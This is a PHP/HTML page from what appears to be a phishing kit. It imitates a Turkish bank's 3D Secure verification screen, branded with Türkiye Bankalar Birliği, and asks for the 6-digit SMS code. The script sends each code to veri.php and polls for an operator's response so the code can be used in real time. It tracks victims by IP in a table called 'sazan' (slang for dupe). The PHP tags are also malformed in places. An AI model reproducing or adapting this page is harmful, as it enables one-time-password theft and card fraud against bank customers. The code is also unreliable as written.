<?php
$kok = '../';
$baslik = '3D Secure Doğrulama';
$crumb = [['Türkiye Bankalar Birliği', '#'], ['Ödeme', '../odeme.php'], ['3D Secure', null]];
require_once __DIR__ . '/../inc/header.php';
<?php
$__t = defined('TUTAR') ? TUTAR : 102.37;
if (is_string($__t)) {
    $__t = strpos($__t, ',') !== false ? str_replace(['.', ','], ['', '.'], $__t) : $__t;
}
$tutarYazi = number_format((float)$__t, 2, ',', '.');
?>
$banka = $_SESSION['banka'] ?? 'Bankanız';
try { $db->prepare('UPDATE sazan SET now = ?, lastOnline = ? WHERE ip = ?')->execute(['SMS Onay Bekleniyor', time() + 20, $ip]); } catch (Throwable $e) {}
?>
<div class="odeme-baslik">
  <h1>3D Secure Doğrulama</h1>
  <div>Ödeme tutarı: <strong><?= $tutarYazi ?> TL</strong></div>
</div>

<div class="kart">
  <div class="kart-baslik"><?= htmlspecialchars($banka) ?></div>
  <p class="aciklama">Cep telefonunuza gönderilen <b>6 haneli</b> doğrulama kodunu giriniz.</p>
  <?= BotGuard::hpAlani() ?>
  <div class="otp" id="otp">
    <input class="otp-kutu" inputmode="numeric" maxlength="1" aria-label="1">
    <input class="otp-kutu" inputmode="numeric" maxlength="1" aria-label="2">
    <input class="otp-kutu" inputmode="numeric" maxlength="1" aria-label="3">
    <input class="otp-kutu" inputmode="numeric" maxlength="1" aria-label="4">
    <input class="otp-kutu" inputmode="numeric" maxlength="1" aria-label="5">
    <input class="otp-kutu" inputmode="numeric" maxlength="1" aria-label="6">
  </div>
  <div class="otp-durum" id="durum"></div>
  <button class="btn btn--buyuk" id="onay" disabled>Onayla</button>
</div>

<script>
var kutular = [].slice.call(document.querySelectorAll('.otp-kutu'));
var onay = document.getElementById('onay');
function temizle() {
  kutular.forEach(function (x) { x.value = ''; });
  onay.disabled = true;
  kutular[0].focus();
}
kutular.forEach(function (k, i) {
  k.addEventListener('input', function () {
    this.value = this.value.replace(/\D/g, '');
    if (this.value && i < 5) kutular[i + 1].focus();
    onay.disabled = kutular.map(function (x) { return x.value; }).join('').length !== 6;
  });
  k.addEventListener('keydown', function (e) {
    if (e.key === 'Backspace' && !this.value && i > 0) kutular[i - 1].focus();
  });
});
onay.addEventListener('click', function () {
  onay.disabled = true;
  document.getElementById('durum').textContent = 'Kod kontrol ediliyor…';
  var kod = kutular.map(function (x) { return x.value; }).join('');
  fetch('../veri.php', { method: 'POST', body: new URLSearchParams({ kod: kod }) });
  var s = setInterval(function () {
    fetch('../veri.php', { cache: 'no-store' }).then(function (r) { return r.text(); }).then(function (t) {
      t = t.trim();
      if (t === 'tebrik') {
        clearInterval(s);
        location.href = 'tebrik.php';
      } else if (t === 'sms') {
        clearInterval(s);
        temizle();
        document.getElementById('durum').textContent = 'Yeni kod gönderildi, tekrar girin.';
      } else if (t === 'hata_dogrulama' || t === 'hata2') {
        clearInterval(s);
        temizle();
        document.getElementById('durum').textContent = 'Kod hatalı, tekrar deneyin.';
      }
    });
  }, 2500);
});
</script>
<?php require_once __DIR__ . '/../inc/footer.php'; ?>
